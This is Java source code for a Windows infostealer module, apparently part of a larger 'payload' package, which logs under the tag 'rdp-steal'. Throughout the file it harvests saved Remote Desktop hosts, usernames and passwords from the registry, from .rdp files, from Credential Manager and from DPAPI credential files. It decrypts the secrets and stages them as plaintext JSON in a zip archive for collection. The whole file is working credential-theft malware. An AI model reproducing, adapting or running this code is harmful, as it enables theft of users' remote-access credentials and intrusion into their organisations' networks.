package dev.jbootstrap.payload.browser;

import java.io.BufferedOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.nio.charset.StandardCharsets;
import java.nio.file.DirectoryStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Map;
import java.util.Set;
import java.util.stream.Stream;
import java.util.zip.CRC32;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import com.sun.jna.Native;
import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.Advapi32Util;
import com.sun.jna.platform.win32.Crypt32Util;
import com.sun.jna.platform.win32.WinReg;
import com.sun.jna.ptr.IntByReference;
import com.sun.jna.ptr.PointerByReference;
import com.sun.jna.win32.StdCallLibrary;
import com.sun.jna.win32.W32APIOptions;

import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.api.Json;

/**
 * Saved RDP sessions: Terminal Server Client registry, {@code *.rdp} files,
 * Credential Manager {@code TERMSRV/*}, and DPAPI credential files
 * ({@code %LOCALAPPDATA%\\Microsoft\\Credentials}) where domain RDP passwords actually live.
 * Output: {@code sessions.json} → {@code clients/RDP/}.
 */
final class RdpSessionsExport {

    private static final String LOG = "rdp-steal";
    private static final String TSC_SERVERS = "Software\\Microsoft\\Terminal Server Client\\Servers";
    private static final String TSC_DEFAULT = "Software\\Microsoft\\Terminal Server Client\\Default";

    private RdpSessionsExport() {}

    record Session(
            String host,
            String port,
            String username,
            String password,
            String domain,
            String displayName,
            String source,
            boolean passwordDecrypted) {}

    record ZipResult(boolean ok, Path zipFile, ClientAppInfo info) {}

    static boolean exists() {
        try {
            if (Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, TSC_SERVERS)) {
                String[] keys = Advapi32Util.registryGetKeys(WinReg.HKEY_CURRENT_USER, TSC_SERVERS);
                if (keys != null && keys.length > 0) {
                    return true;
                }
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        return true; // always try CredMan / DPAPI files on Windows
    }

    static ZipResult collect(Path outZip) {
        List<Session> all = new ArrayList<>();
        List<String> sources = new ArrayList<>();

        collectRegistry(all, sources);
        collectRdpFiles(all, sources);
        collectCredMan(all, sources);

        List<Session> unique = mergeAndDedupe(all);
        if (unique.isEmpty()) {
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "rdp",
                            "RDP",
                            true,
                            0,
                            0,
                            String.join("; ", sources),
                            "no saved RDP sessions found"));
        }

        try {
            String json = buildJson(unique);
            byte[] bytes = json.getBytes(StandardCharsets.UTF_8);
            Files.createDirectories(outZip.getParent());
            try (OutputStream fos = Files.newOutputStream(outZip);
                    BufferedOutputStream bos = new BufferedOutputStream(fos);
                    ZipOutputStream zos = new ZipOutputStream(bos)) {
                zos.setMethod(ZipOutputStream.STORED);
                putStored(zos, "sessions.json", bytes);
            }
            int withPass = 0;
            for (Session s : unique) {
                if (!blank(s.password())) {
                    withPass++;
                }
            }
            DevLog.info(LOG, "sessions=" + unique.size() + " withPassword=" + withPass + " → " + outZip);
            return new ZipResult(
                    true,
                    outZip,
                    new ClientAppInfo(
                            "rdp",
                            "RDP",
                            true,
                            unique.size(),
                            bytes.length,
                            String.join("; ", sources),
                            withPass == 0 ? "sessions found but passwords empty (DPAPI)" : ""));
        } catch (Exception e) {
            DevLog.error(LOG, "zip: " + e.getMessage());
            try {
                Files.deleteIfExists(outZip);
            } catch (IOException ignored) {
                /* ignore */
            }
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo("rdp", "RDP", true, 0, 0, String.join("; ", sources), e.getMessage()));
        }
    }

    private static void collectRegistry(List<Session> out, List<String> sources) {
        try {
            if (!Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, TSC_SERVERS)) {
                return;
            }
            sources.add("registry/Terminal Server Client");
            String[] hosts = Advapi32Util.registryGetKeys(WinReg.HKEY_CURRENT_USER, TSC_SERVERS);
            if (hosts == null) {
                return;
            }
            for (String hostKey : hosts) {
                if (hostKey == null || hostKey.isBlank()) {
                    continue;
                }
                String path = TSC_SERVERS + "\\" + hostKey;
                try {
                    Map<String, Object> vals = Advapi32Util.registryGetValues(WinReg.HKEY_CURRENT_USER, path);
                    String user = str(vals, "UsernameHint");
                    String[] hp = splitHostPort(hostKey);
                    out.add(new Session(
                            hp[0], hp[1], user, "", extractDomain(user), hostKey, "HKCU\\" + path, false));
                } catch (Exception e) {
                    DevLog.warn(LOG, "reg " + hostKey + ": " + e.getMessage());
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "registry: " + e.getMessage());
        }

        try {
            if (Advapi32Util.registryKeyExists(WinReg.HKEY_CURRENT_USER, TSC_DEFAULT)) {
                Map<String, Object> vals = Advapi32Util.registryGetValues(WinReg.HKEY_CURRENT_USER, TSC_DEFAULT);
                for (Map.Entry<String, Object> e : vals.entrySet()) {
                    if (e.getKey() == null || !e.getKey().matches("MRU\\d+")) {
                        continue;
                    }
                    String host = String.valueOf(e.getValue()).trim();
                    if (host.isBlank()) {
                        continue;
                    }
                    String[] hp = splitHostPort(host);
                    out.add(new Session(
                            hp[0],
                            hp[1],
                            "",
                            "",
                            "",
                            host,
                            "HKCU\\" + TSC_DEFAULT + "\\" + e.getKey(),
                            false));
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "MRU: " + e.getMessage());
        }
    }

    private static void collectRdpFiles(List<Session> out, List<String> sources) {
        List<Path> roots = new ArrayList<>();
        String profile = System.getenv("USERPROFILE");
        if (profile != null) {
            roots.add(Path.of(profile, "Documents"));
            roots.add(Path.of(profile, "Desktop"));
            roots.add(Path.of(profile, "Downloads"));
        }

        Set<Path> files = new LinkedHashSet<>();
        for (Path root : roots) {
            if (!Files.isDirectory(root)) {
                continue;
            }
            try (Stream<Path> stream = Files.walk(root, 2)) {
                stream.filter(Files::isRegularFile)
                        .filter(p -> p.getFileName().toString().toLowerCase(Locale.ROOT).endsWith(".rdp"))
                        .forEach(files::add);
            } catch (Exception e) {
                DevLog.warn(LOG, "walk " + root + ": " + e.getMessage());
            }
        }
        if (profile != null) {
            Path def = Path.of(profile, "Documents", "Default.rdp");
            if (Files.isRegularFile(def)) {
                files.add(def);
            }
        }

        for (Path file : files) {
            try {
                Session s = parseRdpFile(file);
                if (s != null) {
                    sources.add("rdp-file/" + file.getFileName());
                    out.add(s);
                }
            } catch (Exception e) {
                DevLog.warn(LOG, "rdp " + file.getFileName() + ": " + e.getMessage());
            }
        }
    }

    private static Session parseRdpFile(Path file) throws IOException {
        String text = Files.readString(file, StandardCharsets.UTF_16LE);
        if (!text.contains("full address") && !text.contains("username")) {
            text = Files.readString(file, StandardCharsets.UTF_8);
        }
        String address = rdpValue(text, "full address");
        String user = rdpValue(text, "username");
        String domain = rdpValue(text, "domain");
        String passHex = rdpValue(text, "password 51");
        if (address.isBlank() && user.isBlank()) {
            return null;
        }
        String[] hp = splitHostPort(address);
        String password = "";
        boolean dec = false;
        if (!passHex.isBlank()) {
            password = decryptRdpPassword51(passHex);
            dec = !password.isBlank();
        }
        if (domain.isBlank()) {
            domain = extractDomain(user);
        }
        return new Session(
                hp[0].isBlank() ? file.getFileName().toString() : hp[0],
                hp[1],
                user,
                password,
                domain,
                file.getFileName().toString(),
                file.toAbsolutePath().toString(),
                dec);
    }

    private static String rdpValue(String text, String key) {
        String[] lines = text.split("\\R");
        String prefix = key.toLowerCase(Locale.ROOT) + ":";
        for (String line : lines) {
            String t = line.trim();
            if (!t.toLowerCase(Locale.ROOT).startsWith(prefix)) {
                continue;
            }
            int second = t.indexOf(':', prefix.length());
            if (second < 0) {
                continue;
            }
            return t.substring(second + 1).trim();
        }
        return "";
    }

    static String decryptRdpPassword51(String hex) {
        try {
            String h = hex.replaceAll("\\s+", "");
            if (h.length() < 4 || h.length() % 2 != 0) {
                return "";
            }
            byte[] data = new byte[h.length() / 2];
            for (int i = 0; i < data.length; i++) {
                data[i] = (byte) Integer.parseInt(h.substring(i * 2, i * 2 + 2), 16);
            }
            for (int skip : new int[] {0, 1}) {
                if (data.length <= skip) {
                    continue;
                }
                try {
                    byte[] slice = skip == 0 ? data : Arrays.copyOfRange(data, skip, data.length);
                    byte[] plain = Crypt32Util.cryptUnprotectData(slice);
                    String s = new String(plain, StandardCharsets.UTF_16LE).replace("\0", "").trim();
                    if (isPrintable(s)) {
                        return s;
                    }
                    s = new String(plain, StandardCharsets.UTF_8).replace("\0", "").trim();
                    if (isPrintable(s)) {
                        return s;
                    }
                } catch (Exception ignored) {
                    /* next */
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "password51: " + e.getMessage());
        }
        return "";
    }

    private static void collectCredMan(List<Session> out, List<String> sources) {
        try {
            List<String> targets = knownTermsrvTargets(out);
            List<Session> creds = CredMan.collectAll(targets);
            if (!creds.isEmpty()) {
                sources.add("Credential Manager / DPAPI Credentials");
                out.addAll(creds);
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "CredMan: " + e.getMessage());
        }
    }

    private static List<String> knownTermsrvTargets(List<Session> existing) {
        LinkedHashSet<String> targets = new LinkedHashSet<>();
        for (Session s : existing) {
            if (s.host() == null || s.host().isBlank()) {
                continue;
            }
            String host = s.host().trim();
            targets.add("TERMSRV/" + host);
            if (!blank(s.port()) && !"3389".equals(s.port())) {
                targets.add("TERMSRV/" + host + ":" + s.port());
            }
        }
        return new ArrayList<>(targets);
    }

    private static List<Session> mergeAndDedupe(List<Session> all) {
        List<Session> merged = new ArrayList<>();
        for (Session s : all) {
            boolean absorbed = false;
            for (int i = 0; i < merged.size(); i++) {
                Session m = merged.get(i);
                if (!hostKey(m).equals(hostKey(s))) {
                    continue;
                }
                String user = !blank(m.username()) ? m.username() : s.username();
                String pass = !blank(m.password()) ? m.password() : s.password();
                boolean dec = m.passwordDecrypted() || s.passwordDecrypted() || !blank(pass);
                String domain = !blank(m.domain()) ? m.domain() : s.domain();
                String port =
                        !blank(m.port()) && !"3389".equals(m.port())
                                ? m.port()
                                : (!blank(s.port()) ? s.port() : m.port());
                String src = m.source() + " + " + s.source();
                merged.set(i, new Session(m.host(), port, user, pass, domain, m.displayName(), src, dec));
                absorbed = true;
                break;
            }
            if (!absorbed) {
                merged.add(s);
            }
        }
        List<Session> out = new ArrayList<>();
        Set<String> seen = new LinkedHashSet<>();
        for (Session s : merged) {
            if (blank(s.host()) && blank(s.username())) {
                continue;
            }
            String k = hostKey(s) + "|" + nullToEmpty(s.username()).toLowerCase(Locale.ROOT);
            if (seen.add(k)) {
                out.add(s);
            } else if (!blank(s.password())) {
                // replace empty-password duplicate
                for (int i = 0; i < out.size(); i++) {
                    Session m = out.get(i);
                    if (hostKey(m).equals(hostKey(s)) && blank(m.password())) {
                        out.set(
                                i,
                                new Session(
                                        m.host(),
                                        m.port(),
                                        !blank(m.username()) ? m.username() : s.username(),
                                        s.password(),
                                        !blank(m.domain()) ? m.domain() : s.domain(),
                                        m.displayName(),
                                        m.source(),
                                        true));
                    }
                }
            }
        }
        return out;
    }

    private static String hostKey(Session s) {
        return (nullToEmpty(s.host()) + ":" + (blank(s.port()) ? "3389" : s.port())).toLowerCase(Locale.ROOT);
    }

    private static String[] splitHostPort(String address) {
        if (address == null || address.isBlank()) {
            return new String[] {"", "3389"};
        }
        String a = address.trim();
        if (a.toUpperCase(Locale.ROOT).startsWith("TERMSRV/")) {
            a = a.substring(8);
        }
        if (a.startsWith("[") && a.contains("]")) {
            int end = a.indexOf(']');
            String host = a.substring(1, end);
            String rest = a.substring(end + 1);
            String port = "3389";
            if (rest.startsWith(":") && rest.length() > 1) {
                port = rest.substring(1);
            }
            return new String[] {host, port};
        }
        int colon = a.lastIndexOf(':');
        if (colon > 0 && a.indexOf(':') == colon) {
            String maybePort = a.substring(colon + 1);
            if (maybePort.matches("\\d{1,5}")) {
                return new String[] {a.substring(0, colon), maybePort};
            }
        }
        return new String[] {a, "3389"};
    }

    private static String extractDomain(String user) {
        if (user == null) {
            return "";
        }
        int slash = user.indexOf('\\');
        if (slash > 0) {
            return user.substring(0, slash);
        }
        int at = user.indexOf('@');
        if (at > 0) {
            return user.substring(at + 1);
        }
        return "";
    }

    private static String str(Map<String, Object> vals, String key) {
        if (vals == null) {
            return "";
        }
        for (Map.Entry<String, Object> e : vals.entrySet()) {
            if (e.getKey() != null && e.getKey().equalsIgnoreCase(key) && e.getValue() != null) {
                return String.valueOf(e.getValue()).trim();
            }
        }
        return "";
    }

    private static boolean blank(String s) {
        return s == null || s.isBlank();
    }

    private static String nullToEmpty(String s) {
        return s == null ? "" : s;
    }

    private static boolean isPrintable(String s) {
        if (s == null || s.isBlank() || s.length() > 512) {
            return false;
        }
        int bad = 0;
        for (int i = 0; i < s.length(); i++) {
            char c = s.charAt(i);
            if (c < 0x20 && c != '\t') {
                bad++;
            }
        }
        return bad * 4 < s.length();
    }

    private static String buildJson(List<Session> sessions) {
        StringBuilder sb = new StringBuilder(512);
        sb.append('{');
        sb.append(Json.longField("updatedAt", System.currentTimeMillis())).append(',');
        sb.append(Json.intField("count", sessions.size())).append(',');
        sb.append("\"sessions\":[");
        for (int i = 0; i < sessions.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            Session s = sessions.get(i);
            sb.append('{');
            sb.append(Json.stringField("host", nullToEmpty(s.host()))).append(',');
            sb.append(Json.stringField("port", nullToEmpty(s.port()))).append(',');
            sb.append(Json.stringField("username", nullToEmpty(s.username()))).append(',');
            sb.append(Json.stringField("password", nullToEmpty(s.password()))).append(',');
            sb.append(Json.stringField("domain", nullToEmpty(s.domain()))).append(',');
            sb.append(Json.stringField("displayName", nullToEmpty(s.displayName()))).append(',');
            sb.append(Json.stringField("source", nullToEmpty(s.source()))).append(',');
            sb.append(Json.boolField("passwordDecrypted", s.passwordDecrypted()));
            sb.append('}');
        }
        sb.append("]}");
        return sb.toString();
    }

    private static void putStored(ZipOutputStream zos, String name, byte[] data) throws IOException {
        ZipEntry entry = new ZipEntry(name);
        entry.setMethod(ZipEntry.STORED);
        entry.setSize(data.length);
        entry.setCompressedSize(data.length);
        CRC32 crc = new CRC32();
        crc.update(data);
        entry.setCrc(crc.getValue());
        zos.putNextEntry(entry);
        zos.write(data);
        zos.closeEntry();
    }

    /**
     * CredEnumerate finds TERMSRV entries but DOMAIN_PASSWORD blobs are often empty
     * for normal apps. Real secrets are in DPAPI credential files.
     */
    private static final class CredMan {
        private static final int CRED_TYPE_GENERIC = 1;
        private static final int CRED_TYPE_DOMAIN_PASSWORD = 2;
        private static final int CRED_TYPE_DOMAIN_VISIBLE_PASSWORD = 4;

        interface Advapi32Cred extends StdCallLibrary {
            Advapi32Cred INSTANCE = Native.load("advapi32", Advapi32Cred.class, W32APIOptions.UNICODE_OPTIONS);

            boolean CredEnumerateW(String filter, int flags, IntByReference count, PointerByReference creds);

            boolean CredReadW(String targetName, int type, int flags, PointerByReference pCredential);

            void CredFree(Pointer cred);
        }

        static List<Session> collectAll(List<String> extraTargets) {
            List<Session> out = new ArrayList<>();
            Set<String> seen = new LinkedHashSet<>();

            enumerateRaw(out, seen);

            for (String target : extraTargets) {
                if (blank(target)) {
                    continue;
                }
                for (int type : new int[] {
                    CRED_TYPE_GENERIC, CRED_TYPE_DOMAIN_PASSWORD, CRED_TYPE_DOMAIN_VISIBLE_PASSWORD
                }) {
                    Session s = credReadRaw(target, type);
                    mergeInto(out, seen, s);
                }
            }

            for (Session s : decryptCredentialFiles()) {
                mergeInto(out, seen, s);
            }
            return out;
        }

        private static void mergeInto(List<Session> out, Set<String> seen, Session s) {
            if (s == null) {
                return;
            }
            String key = hostKey(s) + "|" + nullToEmpty(s.username()).toLowerCase(Locale.ROOT);
            if (seen.add(key)) {
                out.add(s);
                return;
            }
            if (blank(s.password())) {
                return;
            }
            for (int i = 0; i < out.size(); i++) {
                Session m = out.get(i);
                if (hostKey(m).equals(hostKey(s)) && blank(m.password())) {
                    out.set(
                            i,
                            new Session(
                                    m.host(),
                                    m.port(),
                                    !blank(m.username()) ? m.username() : s.username(),
                                    s.password(),
                                    !blank(m.domain()) ? m.domain() : s.domain(),
                                    m.displayName(),
                                    m.source() + " + " + s.source(),
                                    true));
                }
            }
        }

        private static void enumerateRaw(List<Session> out, Set<String> seen) {
            for (String filter : new String[] {"TERMSRV*", null}) {
                IntByReference count = new IntByReference();
                PointerByReference pref = new PointerByReference();
                if (!Advapi32Cred.INSTANCE.CredEnumerateW(filter, 0, count, pref)
                        || count.getValue() <= 0
                        || pref.getValue() == null) {
                    continue;
                }
                try {
                    Pointer arr = pref.getValue();
                    for (int i = 0; i < count.getValue(); i++) {
                        Pointer pCred = arr.getPointer((long) i * Native.POINTER_SIZE);
                        mergeInto(out, seen, parseCredPointer(pCred, "CredEnumerate"));
                    }
                } finally {
                    Advapi32Cred.INSTANCE.CredFree(pref.getValue());
                }
            }
        }

        private static Session credReadRaw(String target, int type) {
            PointerByReference pref = new PointerByReference();
            if (!Advapi32Cred.INSTANCE.CredReadW(target, type, 0, pref) || pref.getValue() == null) {
                return null;
            }
            try {
                return parseCredPointer(pref.getValue(), "CredRead");
            } finally {
                Advapi32Cred.INSTANCE.CredFree(pref.getValue());
            }
        }

        /** CREDENTIALW via absolute offsets (x64 padding after CredentialBlobSize). */
        private static Session parseCredPointer(Pointer p, String via) {
            if (p == null) {
                return null;
            }
            try {
                Pointer targetPtr = p.getPointer(8);
                String target = readWide(targetPtr);
                if (target == null || !target.toUpperCase(Locale.ROOT).startsWith("TERMSRV/")) {
                    return null;
                }

                boolean x64 = Native.POINTER_SIZE == 8;
                int blobSize = x64 ? p.getInt(32) : p.getInt(24);
                Pointer blobPtr = x64 ? p.getPointer(40) : p.getPointer(28);
                Pointer userPtr = x64 ? p.getPointer(72) : p.getPointer(48);

                String user = readWide(userPtr);
                String pass = "";
                if (blobPtr != null && blobSize > 0 && blobSize < 512 * 1024) {
                    pass = decodeCredBlob(blobPtr.getByteArray(0, blobSize));
                }

                String[] hp = splitHostPort(target);
                return new Session(
                        hp[0],
                        hp[1],
                        user == null ? "" : user,
                        pass,
                        extractDomain(user),
                        target,
                        "Credential Manager (" + via + ")",
                        !pass.isBlank());
            } catch (Exception e) {
                DevLog.warn(LOG, "parseCred: " + e.getMessage());
                return null;
            }
        }

        private static List<Session> decryptCredentialFiles() {
            List<Session> out = new ArrayList<>();
            List<Path> dirs = new ArrayList<>();
            String local = System.getenv("LOCALAPPDATA");
            String roaming = System.getenv("APPDATA");
            if (local != null && !local.isBlank()) {
                dirs.add(Path.of(local, "Microsoft", "Credentials"));
            }
            if (roaming != null && !roaming.isBlank()) {
                dirs.add(Path.of(roaming, "Microsoft", "Credentials"));
            }

            for (Path dir : dirs) {
                if (!Files.isDirectory(dir)) {
                    continue;
                }
                try (DirectoryStream<Path> ds = Files.newDirectoryStream(dir)) {
                    for (Path file : ds) {
                        if (!Files.isRegularFile(file)) {
                            continue;
                        }
                        try {
                            byte[] enc = Files.readAllBytes(file);
                            if (enc.length < 32) {
                                continue;
                            }
                            byte[] dec;
                            try {
                                dec = Crypt32Util.cryptUnprotectData(enc);
                            } catch (Exception e) {
                                continue;
                            }
                            if (dec == null || dec.length < 16) {
                                continue;
                            }
                            String probe = new String(dec, StandardCharsets.UTF_16LE);
                            if (!probe.toUpperCase(Locale.ROOT).contains("TERMSRV")) {
                                String ascii = new String(dec, StandardCharsets.ISO_8859_1);
                                if (!ascii.toUpperCase(Locale.ROOT).contains("TERMSRV")) {
                                    continue;
                                }
                            }
                            Session structured = parseDecryptedCredStructured(dec, file.getFileName().toString());
                            if (structured != null) {
                                out.add(structured);
                            }
                            out.addAll(parseTermsrvFromStrings(dec, file.getFileName().toString()));
                        } catch (Exception e) {
                            DevLog.warn(LOG, "credfile " + file.getFileName() + ": " + e.getMessage());
                        }
                    }
                } catch (Exception e) {
                    DevLog.warn(LOG, "cred dir: " + e.getMessage());
                }
            }
            return out;
        }

        /**
         * Decrypted credential file — length-prefixed UTF-16 strings after a variable header,
         * then password blob. Based on Mimikatz / SharpDPAPI layouts.
         */
        private static Session parseDecryptedCredStructured(byte[] data, String fileName) {
            Session best = null;
            for (int headerSkip : new int[] {36, 40, 44, 48, 52, 56, 60, 64, 68, 72, 76, 80}) {
                Session s = tryParseAt(data, headerSkip, fileName);
                if (s == null) {
                    continue;
                }
                if (!blank(s.password())) {
                    return s;
                }
                if (best == null) {
                    best = s;
                }
            }
            return best;
        }

        private static Session tryParseAt(byte[] data, int offset, String fileName) {
            try {
                int pos = offset;
                List<String> strings = new ArrayList<>();
                byte[] lastBlob = null;
                while (pos + 4 <= data.length && strings.size() < 16) {
                    int byteLen = leInt(data, pos);
                    pos += 4;
                    if (byteLen < 0 || byteLen > data.length - pos || byteLen > 8192) {
                        break;
                    }
                    if (byteLen == 0) {
                        strings.add("");
                        continue;
                    }
                    // After we already have a TERMSRV string, a following blob is often the password
                    boolean hasTermsrv = false;
                    for (String x : strings) {
                        if (x.toUpperCase(Locale.ROOT).startsWith("TERMSRV/")) {
                            hasTermsrv = true;
                            break;
                        }
                    }
                    if (hasTermsrv && strings.size() >= 4) {
                        String maybe = (byteLen % 2 == 0)
                                ? new String(data, pos, byteLen, StandardCharsets.UTF_16LE).replace("\0", "")
                                : "";
                        if (byteLen % 2 != 0
                                || (isPrintable(maybe)
                                        && !maybe.toUpperCase(Locale.ROOT).startsWith("TERMSRV/")
                                        && !maybe.equalsIgnoreCase(findUser(strings)))) {
                            lastBlob = Arrays.copyOfRange(data, pos, pos + byteLen);
                            pos += byteLen;
                            break;
                        }
                    }
                    if (byteLen % 2 != 0) {
                        lastBlob = Arrays.copyOfRange(data, pos, pos + byteLen);
                        pos += byteLen;
                        break;
                    }
                    String s = new String(data, pos, byteLen, StandardCharsets.UTF_16LE).replace("\0", "");
                    pos += byteLen;
                    if (pos % 4 != 0) {
                        pos += 4 - (pos % 4);
                    }
                    strings.add(s);
                }

                String target = "";
                for (String s : strings) {
                    if (s.toUpperCase(Locale.ROOT).startsWith("TERMSRV/")) {
                        target = s;
                        break;
                    }
                }
                if (target.isBlank()) {
                    return null;
                }
                String user = findUser(strings);
                String pass = lastBlob != null ? decodeCredBlob(lastBlob) : "";
                if (pass.isBlank()) {
                    // password sometimes last string
                    for (int i = strings.size() - 1; i >= 0; i--) {
                        String s = strings.get(i);
                        if (s.isBlank()
                                || s.equals(user)
                                || s.toUpperCase(Locale.ROOT).startsWith("TERMSRV/")
                                || s.contains("=")) {
                            continue;
                        }
                        if (isPrintable(s)) {
                            pass = s;
                            break;
                        }
                    }
                }
                String[] hp = splitHostPort(target);
                return new Session(
                        hp[0],
                        hp[1],
                        user,
                        pass,
                        extractDomain(user),
                        target,
                        "DPAPI Credentials/" + fileName,
                        !pass.isBlank());
            } catch (Exception e) {
                return null;
            }
        }

        private static String findUser(List<String> strings) {
            for (int i = strings.size() - 1; i >= 0; i--) {
                String s = strings.get(i);
                if (s.isBlank() || s.toUpperCase(Locale.ROOT).startsWith("TERMSRV/")) {
                    continue;
                }
                if (s.contains("=")) {
                    continue;
                }
                return s;
            }
            return "";
        }

        private static List<Session> parseTermsrvFromStrings(byte[] data, String fileName) {
            List<Session> out = new ArrayList<>();
            List<String> strs = extractWideStrings(data, 3);
            for (int i = 0; i < strs.size(); i++) {
                String t = strs.get(i);
                if (!t.toUpperCase(Locale.ROOT).startsWith("TERMSRV/")) {
                    continue;
                }
                String user = "";
                String pass = "";
                for (int j = i + 1; j < Math.min(i + 8, strs.size()); j++) {
                    String s = strs.get(j);
                    if (s.toUpperCase(Locale.ROOT).startsWith("TERMSRV/")) {
                        break;
                    }
                    if (user.isBlank()) {
                        if (s.contains("\\") || s.contains("@") || s.matches("[\\w.-]{1,64}")) {
                            user = s;
                        }
                        continue;
                    }
                    if (pass.isBlank()
                            && isPrintable(s)
                            && !s.equals(user)
                            && !s.contains("=")
                            && s.length() <= 256) {
                        pass = s;
                        break;
                    }
                }
                String[] hp = splitHostPort(t);
                out.add(new Session(
                        hp[0],
                        hp[1],
                        user,
                        pass,
                        extractDomain(user),
                        t,
                        "DPAPI Credentials strings/" + fileName,
                        !pass.isBlank()));
            }
            return out;
        }

        private static List<String> extractWideStrings(byte[] data, int minChars) {
            List<String> out = new ArrayList<>();
            int i = 0;
            while (i + 3 < data.length) {
                if ((i & 1) != 0) {
                    i++;
                    continue;
                }
                int start = i;
                StringBuilder sb = new StringBuilder();
                while (i + 1 < data.length) {
                    int ch = (data[i] & 0xff) | ((data[i + 1] & 0xff) << 8);
                    i += 2;
                    if (ch == 0) {
                        break;
                    }
                    if (ch < 0x20 && ch != '\t') {
                        sb.setLength(0);
                        break;
                    }
                    if (ch > 0xFFFD) {
                        sb.setLength(0);
                        break;
                    }
                    sb.append((char) ch);
                    if (sb.length() > 512) {
                        sb.setLength(0);
                        break;
                    }
                }
                if (sb.length() >= minChars) {
                    out.add(sb.toString());
                }
                if (i == start) {
                    i += 2;
                }
            }
            return out;
        }

        private static int leInt(byte[] data, int off) {
            return ByteBuffer.wrap(data, off, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
        }

        private static String decodeCredBlob(byte[] blob) {
            if (blob == null || blob.length == 0) {
                return "";
            }
            String u16 = new String(blob, StandardCharsets.UTF_16LE).replace("\0", "").trim();
            if (isPrintable(u16)) {
                return u16;
            }
            String u8 = new String(blob, StandardCharsets.UTF_8).replace("\0", "").trim();
            if (isPrintable(u8)) {
                return u8;
            }
            try {
                byte[] plain = Crypt32Util.cryptUnprotectData(blob);
                u16 = new String(plain, StandardCharsets.UTF_16LE).replace("\0", "").trim();
                if (isPrintable(u16)) {
                    return u16;
                }
            } catch (Exception ignored) {
                /* ignore */
            }
            return "";
        }

        private static String readWide(Pointer p) {
            return p == null ? null : p.getWideString(0);
        }
    }
}
